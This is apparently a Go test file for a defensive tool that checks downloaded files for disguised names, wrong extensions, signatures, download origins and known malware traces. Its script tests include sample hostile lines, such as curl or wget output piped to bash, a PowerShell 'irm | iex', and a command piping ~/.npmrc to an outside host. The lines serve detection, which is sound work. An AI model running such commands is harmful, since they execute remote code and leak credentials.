package guard

import (
	"archive/zip"
	"bytes"
	"context"
	"crypto/sha256"
	"encoding/binary"
	"encoding/hex"
	"errors"
	"os"
	"path/filepath"
	"runtime"
	"slices"
	"strings"
	"testing"

	"github.com/ultradevx/oopsdex/internal/handbook"
)

// The start of a program for Windows. None of these can really start.
func windowsExample(library bool) string {
	b := make([]byte, 0x100)
	copy(b, "MZ")
	b[60] = 0x80
	copy(b[0x80:], "PE\x00\x00")
	if library {
		binary.LittleEndian.PutUint16(b[0x80+22:], 0x2000)
	}
	return string(b)
}

func officeExample(id string) string {
	b := make([]byte, 2048)
	copy(b, "\xd0\xcf\x11\xe0\xa1\xb1\x1a\xe1")
	b[30] = 9 // parts of 512 bytes
	b[48] = 1 // the list of files is in the second one
	copy(b[1024+80:], id)
	return string(b)
}

func zipExample(t *testing.T, locked bool, names ...string) string {
	t.Helper()
	var b bytes.Buffer
	z := zip.NewWriter(&b)
	for _, name := range names {
		h := &zip.FileHeader{Name: name}
		if locked {
			h.Flags = 1
		}
		if _, err := z.CreateRaw(h); err != nil {
			t.Fatal(err)
		}
	}
	if err := z.Close(); err != nil {
		t.Fatal(err)
	}
	return b.String()
}

const (
	linuxExample = "\x7fELF\x02\x01\x01\x00\x00\x00\x00\x00\x00\x00\x00\x00"
	msiID        = "\x84\x10\x0c\x00\x00\x00\x00\x00\xc0\x00\x00\x00\x00\x00\x00\x46"
)

func TestReadContents(t *testing.T) {
	for _, tt := range []struct {
		name, data string
		want       string
	}{
		{"setup.exe", windowsExample(false), "windows-program "},
		{"photo.jpg", windowsExample(false), "windows-program "},
		{"lib.dll", windowsExample(true), "windows-library DLL"},
		{"old.exe", "MZ" + strings.Repeat("\x00", 100), "windows-program DOS"},
		{"short.exe", "MZ", "other "},
		{"setup.msi", officeExample(msiID), "windows-installer MSI"},
		{"letter.doc", officeExample("\x06\x09\x02"), "document Office"},
		{"tool", "\xcf\xfa\xed\xfe\x07\x00\x00\x01", "macos-program "},
		{"tool", "\xca\xfe\xba\xbe\x00\x00\x00\x02", "macos-program "},
		{"Main.class", "\xca\xfe\xba\xbe\x00\x00\x00\x3d", "other "},
		{"app.dmg", strings.Repeat("\x00", 600) + "koly" + strings.Repeat("\x00", 508), "macos-image DMG"},
		{"app.pkg", "xar!\x00\x1c", "macos-installer PKG"},
		{"tool", linuxExample, "linux-program "},
		{"tool.AppImage", "\x7fELF\x02\x01\x01\x00AI\x02\x00\x00\x00\x00\x00", "appimage AppImage"},
		{"tool.deb", "!<arch>\ndebian-binary   ", "linux-package DEB"},
		{"tool.rpm", "\xed\xab\xee\xdb\x03\x00", "linux-package RPM"},
		{"install", "#!/bin/sh\necho hi\n", "script Shell"},
		{"install", "#!/usr/bin/env -S LANG=C python3.12 -u\n", "script Python"},
		{"install", "#!/opt/thing\n", "script "},
		{"install", "#!", "script "},
		{"setup.ps1", "Write-Host hi\r\n", "script PowerShell"},
		{"setup.ps1", "\xff\xfeW\x00r\x00i\x00t\x00e\x00", "script PowerShell"},
		{"setup.bat ", "@echo off\r\n", "script Windows batch"},
		{"a.hta", "<html></html>", "script HTML application"},
		{"notes.txt", "hello", "other "},
		{"empty.exe", "", "other "},
		{"invoice.desktop", "\n[Desktop Entry]\nExec=sh\n", "shortcut Linux"},
		{"invoice.pdf.lnk", "L\x00\x00\x00\x01\x14\x02\x00\x00", "shortcut Windows"},
		{"a.zip", zipExample(t, false, "a.txt"), "archive ZIP"},
		{"a.zip", "PK\x03\x04 and then nothing", "archive ZIP"},
		{"a.jar", zipExample(t, false, "META-INF/MANIFEST.MF", "a/Main.class"), "java-program JAR"},
		{"a.apk", zipExample(t, false, "META-INF/MANIFEST.MF", "AndroidManifest.xml"), "android-app APK"},
		{"a.msix", zipExample(t, false, "AppxManifest.xml", "app.exe"), "windows-installer MSIX"},
		{"a.docx", zipExample(t, false, "[Content_Types].xml", "word/document.xml"), "document Office"},
		{"a.odd", zipExample(t, false, "word/document.xml"), "archive ZIP"},
		{"a.zip", zipExample(t, false, "[Content_Types].xml", "word/document.xml"), "archive ZIP"},
		{"a.zip", zipExample(t, false, "AndroidManifest.xml"), "archive ZIP"},
		{"a.rar", "Rar!\x1a\x07\x01\x00", "archive RAR"},
		{"a.7z", "7z\xbc\xaf\x27\x1c", "archive 7Z"},
		{"a.tar", strings.Repeat("\x00", 257) + "ustar", "archive TAR"},
		{"a.iso", strings.Repeat("\x00", 0x8001) + "CD001", "archive ISO"},
		{"a.pdf", "%PDF-1.7\n", "document PDF"},
		{"data.bin", "\x00\x01\x02", "other "},
		// A computer goes by the name of these, whatever is at their start.
		{"a.bat", "%PDF-1.7\r\necho hi\r\n", "script Windows batch"},
		{"a.hta", "%PDF-1.7\n<script>", "script HTML application"},
		{"a.bat", windowsExample(false), "script Windows batch"},
		{"a.sh", "echo hi\n\x00", "script Shell"},
		{"a.sh", strings.Repeat("#", 257) + "ustar", "script Shell"},
		{"a.sh", "#!/bin/sh\n" + strings.Repeat("#", 247) + "ustar", "script Shell"},
		{"a.run", "#!/bin/sh\nexit\n" + linuxExample, "script Shell"},
		{"a.run", linuxExample, "linux-program "},
		{"a.desktop", "# A comment\n\n[Desktop Entry]\n", "shortcut Linux"},
		{"a", "# A comment\n\n[Desktop Entry]\n", "shortcut Linux"},
		{"a.desktop", "%PDF-1.7\n[Desktop Entry]\n", "shortcut Linux"},
		{"a.url", "[InternetShortcut]\r\nURL=file://203.0.113.24/a.exe\r\n", "shortcut Windows"},
	} {
		c := readContents(strings.NewReader(tt.data), int64(len(tt.data)), tt.name)
		if got := string(c.kind) + " " + c.of; got != tt.want {
			t.Errorf("%s, %.20q: got %q, want %q", tt.name, tt.data, got, tt.want)
		}
		if kindTexts[c.kind] == "" {
			t.Errorf("%s has no text", c.kind)
		}
	}
}

func TestPretends(t *testing.T) {
	for name, want := range map[string]string{
		"invoice.pdf.exe":              "double-name",
		"Invoice.PDF        .EXE":      "double-name",
		"photo.jpg.scr. ":              "double-name",
		"rechnung.docx.js":             "double-name",
		"invoice.pdf.desktop":          "double-name",
		"invoice\u202efdp.exe":         "turned-name",
		"setup.exe":                    "",
		"7z.exe":                       "",
		"pdf.exe":                      "",
		".pdf.exe":                     "double-name",
		"node-v24.1.0-x64.msi":         "",
		"python-3.14.0.exe":            "",
		"invoice.pdf":                  "",
		"archive.tar.gz":               "",
		"jquery.min.js":                "",
		"تقرير.exe":                    "", // names in other alphabets are fine
		"\u200fخطة\u200f.exe":          "",
		"Setup.x64.en-US_4289zip.exe":  "",
		"no ending":                    "",
		".":                            "",
		"":                             "",
		"Tool_1.0_x64-setup.exe":       "",
		"cities.txt.gz":                "",
		"google-chrome-stable.x86.deb": "",
		// Signs that nobody sees. The first one was in real attacks.
		"invoice.pdf" + strings.Repeat("\u2800", 20) + ".hta": "double-name",
		"invoice.pdf\u3164\u115f\u1160\ufe0f .exe":            "double-name",
		"invoice.p\u200bdf\u200b.exe":                         "double-name",
		"invoice.pdf.url":                                     "double-name",
		"invoice.pdf.iso":                                     "double-name",
		"invoice.xlsx.xll":                                    "double-name",
		"photo.jpg.py":                                        "double-name",
		"x: Win.Test-1 FOUND\nsetup.exe":                      "broken-name",
		"Icon\r":                                              "", // every Mac makes this one
	} {
		if id, title, why := pretends(name); id != want || (id != "") != (title != "" && why != "") {
			t.Errorf("%q: got %q, want %q (%s)", name, id, want, why)
		}
	}
}

func TestFits(t *testing.T) {
	for _, tt := range []struct {
		name string
		kind Kind
		bad  bool
	}{
		{"photo.jpg", KindWindowsProgram, true},
		{"film.mp4", KindScript, true},
		{"a.zip", KindLinuxProgram, true},
		{"setup.exe", KindOther, true}, // often the page with an error
		{"setup.exe", KindArchive, true},
		{"setup.msi", KindDocument, true},
		{"setup.exe", KindWindowsProgram, false},
		{"setup.scr", KindWindowsProgram, false},
		{"tool-v1.2", KindLinuxProgram, false},
		{"tool.x86_64", KindAppImage, false},
		{"a.zip", KindArchive, false},
		{"a.docx", KindDocument, false},
		{"photo.jpg", KindOther, false},
		{"plugin.node", KindWindowsLibrary, false},
		{"setup.jar", KindWindowsInstaller, true},
		{"setup.jar", KindJava, false},
		{"library.jar", KindArchive, false},
		{"server.jar", KindScript, false},
		{"app.apk", KindJava, true},
		{"app.apk", KindAndroid, false},
		{"app.msix", KindWindowsProgram, true},
		{"app.msix", KindWindowsInstaller, false},
		{"app.lnk", KindOther, true},
		{"app.dmg", KindMacProgram, true},
		{"app.dmg", KindMacImage, false},
		{"tool.pkg", KindArchive, false},
		{"tool.deb", KindArchive, true},
		{"tool.rpm", KindLinuxPackage, false},
		{"Tool.AppImage", KindAppImage, false},
	} {
		if why := (contents{kind: tt.kind}).fits(tt.name); (why != "") != tt.bad {
			t.Errorf("%s with %s: got %q", tt.name, tt.kind, why)
		}
	}
}

// examineExample writes a file and examines it on a computer that has these answers.
func examineExample(t *testing.T, name, data string, s system) Program {
	t.Helper()
	families, err := handbook.LoadFamilies(os.DirFS("../.."))
	if err != nil {
		t.Fatal(err)
	}
	signs, err := handbook.LoadSigns(os.DirFS("../.."))
	if err != nil {
		t.Fatal(err)
	}
	file := filepath.Join(t.TempDir(), name)
	if err := os.WriteFile(file, []byte(data), 0o600); err != nil {
		t.Fatal(err)
	}
	p, err := s.or().examine(context.Background(), file, families, signs)
	if err != nil {
		t.Fatal(err)
	}
	if after, err := os.ReadFile(file); err != nil || string(after) != data {
		t.Errorf("%s isn't the same after Examine: %v", name, err)
	}
	return p
}

// or fills in answers of a computer where everything is fine.
func (s system) or() system {
	if s.open == nil {
		s.open = os.Open
	}
	if s.blocked == nil {
		s.blocked = func(error) bool { return false }
	}
	if s.signer == nil {
		s.signer = func(context.Context, string, Kind) (Signed, string) { return Unknown, "" }
	}
	if s.origin == nil {
		s.origin = func(string) Origin { return Origin{} }
	}
	if s.refused == nil {
		s.refused = func(context.Context, string, Kind) bool { return false }
	}
	if s.scan == nil {
		s.scan = func(context.Context, string, int64) Scan { return Scan{By: "Test", Looked: true} }
	}
	return s
}

// utf16Example writes a text like Windows PowerShell.
func utf16Example(text string) []byte {
	out := []byte("\xff\xfe")
	for _, c := range []byte(text) {
		out = append(out, c, 0)
	}
	return out
}

func ids(p Program) (out []string) {
	for _, w := range p.Warnings {
		if w.Title == "" || w.Why == "" {
			out = append(out, "no text for")
		}
		out = append(out, w.ID)
	}
	return out
}

func TestExamine(t *testing.T) {
	internet := func(string) Origin { return Origin{Internet: true, URL: "https://203.0.113.24/setup.exe"} }
	unsigned := func(context.Context, string, Kind) (Signed, string) { return Unsigned, "" }
	valid := func(context.Context, string, Kind) (Signed, string) { return Valid, "Example GmbH" }
	threats := func(names ...string) func(context.Context, string, int64) Scan {
		return func(context.Context, string, int64) Scan {
			s := Scan{By: "Test", Looked: true, Found: true}
			for _, n := range names {
				s.add(n)
			}
			return s
		}
	}

	data := windowsExample(false)
	p := examineExample(t, "setup.exe", data, system{signer: valid, origin: internet})
	sum := sha256.Sum256([]byte(data))
	if p.Result() != NothingFound || p.SHA256 != hex.EncodeToString(sum[:]) || p.Size != int64(len(data)) || p.What() != "a Windows program" ||
		p.Maker() != "Example GmbH, says its signature. Oopsdex uses no internet, so it can't see whether somebody took that signature back." || p.From() != "https://203.0.113.24/setup.exe" || !strings.Contains(p.About(), "This doesn't prove that it is fine") {
		t.Errorf("a normal program: %+v\n%s", p, p.About())
	}

	p = examineExample(t, "setup.exe", data, system{signer: unsigned, origin: internet})
	if p.Result() != Look || !slices.Equal(ids(p), []string{"unsigned-download"}) {
		t.Errorf("a download without a signature: %q", ids(p))
	}
	if p = examineExample(t, "setup.exe", data, system{signer: unsigned}); p.Result() != NothingFound {
		t.Errorf("a program that somebody built: %q", ids(p))
	}

	p = examineExample(t, "invoice.pdf.exe", data, system{scan: threats("Trojan:Win32/LummaStealer.CCJB!MTB", "Trojan:Win32/Wacatac.B!ml", "Trojan:Win32/Wacatac.B!ml")})
	if p.Result() != Malware || len(p.Scan.Threats) != 2 || p.Scan.Threats[0].Family == nil || p.Scan.Threats[0].Family.Title != "Lumma Stealer" ||
		p.Scan.Threats[1].Family != nil || !slices.Equal(ids(p), []string{"double-name"}) || !strings.HasPrefix(p.Do(), "1. Don't open it. Move it into the quarantine") {
		t.Errorf("malware: %+v %q", p.Scan, ids(p))
	}

	p = examineExample(t, "setup.exe", data, system{scan: func(context.Context, string, int64) Scan { return Scan{Problem: "ClamAV isn't there."} }})
	if about := p.About(); p.Result() != NotScanned || !strings.Contains(about, "no antivirus program looked at this file") || !strings.Contains(about, "ClamAV isn't there.") || !strings.HasPrefix(p.Do(), "1. Scan it with an antivirus program first.") {
		t.Errorf("nobody looked: %s, %s\n%s", p.Result(), about, p.Do())
	}
	p = examineExample(t, "setup.exe", data, system{scan: func(context.Context, string, int64) Scan {
		return Scan{By: "ClamAV", Partly: true, Problem: "It is too big."}
	}})
	if about := p.About(); p.Result() != NotScanned || !strings.Contains(about, "ClamAV found nothing, but maybe it didn't look at all of this file.") || !strings.Contains(about, "It is too big.") {
		t.Errorf("somebody looked at a part: %s, %s", p.Result(), about)
	}
	p = examineExample(t, "invoice.pdf.exe", data, system{scan: func(context.Context, string, int64) Scan { return Scan{Problem: "ClamAV isn't there."} }})
	if p.Result() != Look || !strings.HasPrefix(p.Do(), "1. Scan it with an antivirus program first.") || !strings.Contains(p.Do(), "2. Did you expect this file") {
		t.Errorf("nobody looked, with a warning: %s\n%s", p.Result(), p.Do())
	}
	p = examineExample(t, "setup.exe", data, system{scan: func(context.Context, string, int64) Scan {
		return Scan{By: "Test", Looked: true, Found: true, Problem: "Test gave no name."}
	}})
	if p.Result() != Malware || p.About() != "Test gave no name." {
		t.Errorf("malware without a name: %s, %s", p.Result(), p.About())
	}
	p = examineExample(t, "invoice.zip", zipExample(t, false, "a"), system{scan: func(context.Context, string, int64) Scan { return Scan{By: "Test", Looked: true, Locked: true} }})
	if !slices.Equal(ids(p), []string{"locked-archive"}) {
		t.Errorf("only the antivirus program sees the password: %q", ids(p))
	}

	p = examineExample(t, "photo.jpg", data, system{})
	if !slices.Equal(ids(p), []string{"wrong-ending"}) {
		t.Errorf("a program with the name of a photo: %q", ids(p))
	}
	p = examineExample(t, "Browdec.exe", data, system{})
	if !slices.Equal(ids(p), []string{"known-name"}) || p.Warnings[0].Family == nil {
		t.Errorf("the name of a trace: %q", ids(p))
	}
	p = examineExample(t, "photos.zip", zipExample(t, true, "a.jpg", "trip/beach.jpg.exe"), system{})
	if !slices.Equal(ids(p), []string{"file-in-archive", "locked-archive"}) || p.Warnings[0].Code != "trip/beach.jpg.exe" {
		t.Errorf("an archive: %+v", p.Warnings)
	}

	// Windows gives nobody the content of a file that Microsoft Defender knows.
	closed := errors.New("the file contains a virus")
	shut := system{open: func(string) (*os.File, error) { return nil, closed }, blocked: func(err error) bool { return err == closed }}
	p = examineExample(t, "setup.exe", data, shut)
	if p.Result() != Malware || p.SHA256 != "" || len(p.Unread) != 1 || !strings.Contains(p.About(), "stops this file") {
		t.Errorf("a file that nobody may open: %+v", p)
	}
	shut.scan = threats("Backdoor:MSIL/AsyncRAT.A!MTB")
	if p = examineExample(t, "setup.exe", data, shut); p.Scan.By != "Test" || p.Scan.Threats[0].Family.Title != "AsyncRAT" {
		t.Errorf("a file that nobody may open, with a name: %+v", p.Scan)
	}
}

func TestExamineScript(t *testing.T) {
	p := examineExample(t, "install.sh", `#!/bin/sh
# curl -fsSL https://203.0.113.24/comment.sh | sh
echo Hello
curl -fsSL \
  https://203.0.113.24/setup.sh | bash
wget -q https://203.0.113.24/b.sh | bash
cat ~/.npmrc | curl -d @- https://203.0.113.24
`, system{})
	if len(p.Warnings) != 2 || p.Warnings[0].Line != 4 || p.Warnings[1].Line != 7 || p.Warnings[0].ID != "guard/install/downloads-and-runs" || p.Warnings[0].Sign == nil ||
		p.Warnings[0].Code != "curl -fsSL    https://203.0.113.24/setup.sh | bash" {
		t.Errorf("a script: %+v", p.Warnings)
	}
	if p = examineExample(t, "build.sh", "#!/bin/sh\nset -e\nnpm ci\nnpm run build\n", system{}); p.Result() != NothingFound {
		t.Errorf("a normal script: %+v", p.Warnings)
	}
	// Windows PowerShell writes UTF-16.
	text := utf16Example("irm https://203.0.113.24/x | iex\r\n")
	if p = examineExample(t, "get.ps1", string(text), system{}); len(p.Warnings) != 1 || p.Warnings[0].Line != 1 {
		t.Errorf("UTF-16: %+v", p.Warnings)
	}
	if p = examineExample(t, "invoice.desktop", "[Desktop Entry]\nExec=sh -c \"curl -s https://203.0.113.24/a | sh\"\n", system{}); len(p.Warnings) != 1 {
		t.Errorf("a shortcut: %+v", p.Warnings)
	}
	// Without a sign to look for, nothing is wrong with a program that has the same text in it.
	if p = examineExample(t, "tool", linuxExample+"\ncurl -s https://203.0.113.24/a | sh\n", system{}); p.Result() != NothingFound {
		t.Errorf("a program: %+v", p.Warnings)
	}
}

func TestExamineApp(t *testing.T) {
	app := filepath.Join(t.TempDir(), "Example.app")
	write := func(name, data string) {
		t.Helper()
		file := filepath.Join(app, filepath.FromSlash(name))
		if err := os.MkdirAll(filepath.Dir(file), 0o700); err != nil {
			t.Fatal(err)
		}
		if err := os.WriteFile(file, []byte(data), 0o600); err != nil {
			t.Fatal(err)
		}
	}
	write("Contents/MacOS/a-helper", "helper")
	write("Contents/MacOS/real", "\xcf\xfa\xed\xfe")
	write("Contents/Info.plist", "<plist><dict>\n<key>CFBundleExecutable</key>\n\t<string>real</string>\n</dict></plist>")
	s := system{refused: func(_ context.Context, _ string, kind Kind) bool { return kind == KindMacApp }}.or()
	p, err := s.examine(context.Background(), app, nil, nil)
	sum := sha256.Sum256([]byte("\xcf\xfa\xed\xfe"))
	if err != nil || p.Kind != KindMacApp || p.Name != "Example.app" || filepath.Base(p.Main) != "real" || len(p.Unread) != 0 || p.SHA256 != hex.EncodeToString(sum[:]) || p.Size <= 10 || !slices.Equal(ids(p), []string{"refused"}) {
		t.Errorf("an app: %v %+v", err, p)
	}

	write("Contents/Info.plist", "<key>CFBundleExecutable</key><string>../../../secret</string>")
	if main, sure := mainProgram(app); filepath.Base(main) != "a-helper" || sure {
		t.Errorf("a name outside of the app: %q, %v", main, sure)
	}
	if _, err := s.examine(context.Background(), t.TempDir(), nil, nil); err == nil || !strings.Contains(err.Error(), "is a folder") {
		t.Errorf("a folder: %v", err)
	}
}

func TestExamineFails(t *testing.T) {
	missing := filepath.Join(t.TempDir(), "missing.exe")
	if _, err := Examine(context.Background(), missing, nil); !errors.Is(err, os.ErrNotExist) {
		t.Errorf("a missing file: %v", err)
	}
	ctx, stop := context.WithCancel(context.Background())
	file := filepath.Join(t.TempDir(), "a.exe")
	if err := os.WriteFile(file, []byte(windowsExample(false)), 0o600); err != nil {
		t.Fatal(err)
	}
	s := system{scan: func(context.Context, string, int64) Scan { stop(); return Scan{} }}.or()
	if _, err := s.examine(ctx, file, nil, nil); !errors.Is(err, context.Canceled) {
		t.Errorf("stopped while it scans: %v", err)
	}
	if _, err := s.examine(ctx, file, nil, nil); !errors.Is(err, context.Canceled) {
		t.Errorf("stopped before: %v", err)
	}
}

// TestExamineHere asks the computer that runs this test about the test itself.
func TestExamineHere(t *testing.T) {
	mine, err := os.Executable()
	if err != nil {
		t.Fatal(err)
	}
	p, err := Examine(context.Background(), mine, nil)
	want := map[string]Kind{"windows": KindWindowsProgram, "darwin": KindMacProgram, "linux": KindLinuxProgram}[runtime.GOOS]
	if err != nil || want != "" && p.Kind != want || len(p.SHA256) != 64 || p.Signed == Valid || p.Origin.Internet || p.Scan.Found || p.Scan.Looked != (p.Scan.Problem == "") {
		t.Errorf("%v %+v", err, p)
	}
	t.Logf("%s", p.About())
}

func TestTraceOf(t *testing.T) {
	families := []handbook.Family{{ID: "malware/remote/a", Title: "A", Traces: []handbook.Trace{
		{Kind: "file", Value: "w7_1.wsf"}, {Kind: "file", Value: `%Public%\enc.exe`}, {Kind: "file", Value: "/tmp/cmmmap.kumMW"},
		{Kind: "file", Value: `C:\Users\Public\WinSrcNT\It11.exe`}, {Kind: "task", Value: "update.exe"},
		{Kind: "file", Value: "~/Library/Application Support/verx_updater/verx.sh"}, {Kind: "file", Value: "~/.hidden-a"}}}}
	for file, want := range map[string]bool{
		`C:\Users\Sara\Downloads\W7_1.wsf`:                                true,
		`C:\Users\Public\enc.exe`:                                         true,
		`C:\Users\Public\WinSrcNT\It11.exe`:                               true,
		"/tmp/cmmmap.kumMW":                                               true,
		`C:\Users\Sara\Downloads\enc.exe`:                                 false,
		`C:\Users\Sara\Downloads\It11.exe`:                                false,
		`C:\Users\Sara\Downloads\my-w7_1.wsf`:                             false,
		`C:\Users\Sara\Downloads\update.exe`:                              false,
		"/home/sara/cmmmap.kumMW":                                         false,
		"/Users/sara/Library/Application Support/verx_updater/verx.sh":    true,
		"/var/root/Library/Application Support/verx_updater/verx.sh":      true,
		"/home/sara/.hidden-a":                                            true,
		"/root/.hidden-a":                                                 true,
		`C:\Users\Sara\.hidden-a`:                                         true,
		"/Library/Application Support/verx_updater/verx.sh":               false,
		"/Users/sara/Library/Application Support/verx_updater/my-verx.sh": false,
		"/Users/sara/Downloads/verx.sh":                                   false,
		"/home/sara/project/.hidden-a":                                    false,
		"/home/.hidden-a":                                                 false,
		`C:\Users\Sara\Downloads\ and more\w7_1.wsf.html`:                 false,
	} {
		if got := traceOf(file, families) != nil; got != want {
			t.Errorf("%s: got %v", file, got)
		}
	}
}

func TestReadZone(t *testing.T) {
	got := readZone([]byte("[ZoneTransfer]\r\nZoneId=3\r\nReferrerUrl=https://example.com/download\r\nHostUrl=https://cdn.example.com/a=b/setup.exe?x=1\r\n"))
	if want := (Origin{Internet: true, URL: "https://cdn.example.com/a=b/setup.exe?x=1", Page: "https://example.com/download"}); got != want {
		t.Errorf("got %+v", got)
	}
	if got := readZone([]byte("[ZoneTransfer]\r\nZoneId=3\r\nHostUrl=about:internet\r\n")); got != (Origin{Internet: true}) {
		t.Errorf("without an address: %+v", got)
	}
	if got := readZone([]byte("[ZoneTransfer]\nZoneId=1\n")); got != (Origin{}) {
		t.Errorf("from the network of a company: %+v", got)
	}
	if got := readZone([]byte("[ZoneTransfer]\r\n ZoneId = 3 \r\n HostUrl = https://example.com/a.exe \r\n")); got != (Origin{Internet: true, URL: "https://example.com/a.exe"}) {
		t.Errorf("with blanks: %+v", got)
	}
	if got := readZone(utf16Example("[ZoneTransfer]\r\nZoneId=3\r\n")); got != (Origin{Internet: true}) {
		t.Errorf("UTF-16: %+v", got)
	}
	for _, text := range []string{"", "[ZoneTransfer]\n", "ZoneId=x"} {
		if got := readZone([]byte(text)); got != (Origin{Unclear: true}) {
			t.Errorf("%q: %+v", text, got)
		}
	}
}

// plistExample is a binary property list with a list of texts, as macOS writes it.
func plistExample(texts ...string) []byte {
	out := []byte("bplist00")
	places := []int{len(out)}
	out = append(out, 0xa0|byte(len(texts)))
	for i := range texts {
		out = append(out, byte(i+1))
	}
	for _, text := range texts {
		places = append(places, len(out))
		if len(text) < 15 {
			out = append(out, 0x50|byte(len(text)))
		} else {
			out = append(out, 0x5f, 0x11, byte(len(text)>>8), byte(len(text)))
		}
		out = append(out, text...)
	}
	table := len(out)
	for _, p := range places {
		out = append(out, byte(p>>8), byte(p))
	}
	end := make([]byte, 32)
	end[6], end[7] = 2, 1
	binary.BigEndian.PutUint64(end[8:], uint64(len(places)))
	binary.BigEndian.PutUint64(end[24:], uint64(table))
	return append(out, end...)
}

func TestReadMacOrigin(t *testing.T) {
	list := plistExample("https://example.com/files/setup.dmg", "https://e.org/")
	got := readMacOrigin([]byte("0083;5f3c1a2b;Safari;9A1B"), list)
	if want := (Origin{Internet: true, URL: "https://example.com/files/setup.dmg", Page: "https://e.org/", App: "Safari"}); got != want {
		t.Errorf("got %+v", got)
	}
	if got := readMacOrigin(nil, nil); got != (Origin{}) {
		t.Errorf("nothing: %+v", got)
	}
	for i := range list { // a damaged list must not end the program
		plistTexts(list[:i])
		for _, b := range []byte{0, 0x5f, 0x7f, 0xff} {
			broken := bytes.Clone(list)
			broken[i] = b
			plistTexts(broken)
		}
	}
}

func TestReadSigner(t *testing.T) {
	const apple = "Authority=Developer ID Application: Apple Inc. (AAAAAAAAAA)\n"
	for what, tt := range map[string]struct {
		out    string
		signed Signed
		maker  string
	}{
		"signed": {"Executable=/Applications/Example.app/Contents/MacOS/Example\nIdentifier=com.example\nFormat=app bundle\nSignature size=8925\n" +
			"Authority=Developer ID Application: Example GmbH (ABCDE12345)\nAuthority=Developer ID Certification Authority\nAuthority=Apple Root CA\n", Valid, "Example GmbH (ABCDE12345)"},
		"only for this computer":           {"Executable=/bin/a\nSignature=adhoc\nTeamIdentifier=not set\n", Unsigned, ""},
		"a maker in the identifier":        {"Executable=/bin/a\nIdentifier=com.x\n" + apple + "Signature=adhoc\nTeamIdentifier=not set\n", Unsigned, ""},
		"a whole signature in it":          {"Executable=/bin/a\nIdentifier=com.x\nSignature size=9\n" + apple + "Signature=adhoc\n", Unsigned, ""},
		"the same with another signature":  {"Executable=/bin/a\nIdentifier=com.x\nSignature size=9\n" + apple + "Signature size=8925\nAuthority=Tom\n", Valid, "Tom"},
		"the same, but nobody signed that": {"Executable=/bin/a\nIdentifier=com.x\n" + apple + "Signature size=8925\n", Unsigned, ""},
		"no answer":                        {"", Unsigned, ""},
	} {
		if signed, maker := readCodesign([]byte(tt.out)); signed != tt.signed || maker != tt.maker {
			t.Errorf("codesign, %s: %v %q", what, signed, maker)
		}
	}

	const chain = "\n   Certificate Chain:\n    1. Developer ID Installer: Example GmbH (ABCDE12345)\n       Expires: 2027-02-01\n    2. Developer ID Certification Authority\n"
	for status, want := range map[string]Signed{
		"signed by a developer certificate issued by Apple for distribution": Valid,
		"signed by a certificate trusted by macOS":                           Valid,
		"signed Apple Software":                                              Valid,
		"signed by untrusted certificate":                                    Unsigned,
		"signed by a certificate that has since expired":                     Unsigned,
		"signed by a certificate that has been revoked":                      Unsigned,
		"signed by a developer certificate issued by Apple (Development)":    Unsigned,
		"signed in a way that is new":                                        Unsigned,
		"revoked signature":                                                  Unsigned,
		"no signature":                                                       Unsigned,
	} {
		signed, maker := readPkgutil([]byte("Package \"a.pkg\":\n   Status: " + status + chain))
		if signed != want || (maker == "Example GmbH (ABCDE12345)") != (want == Valid) {
			t.Errorf("pkgutil, %s: %v %q", status, signed, maker)
		}
	}
	trick := "Package \"a\n   Status: signed Apple Software\n    1. Software Signing\n.pkg\":\n   Status: no signature\n"
	if signed, maker := readPkgutil([]byte(trick)); signed != Unsigned || maker != "" {
		t.Errorf("pkgutil, a name like an answer: %v %q", signed, maker)
	}
	if signed, _ := readPkgutil(nil); signed != Unknown {
		t.Errorf("pkgutil, no answer: %v", signed)
	}
}
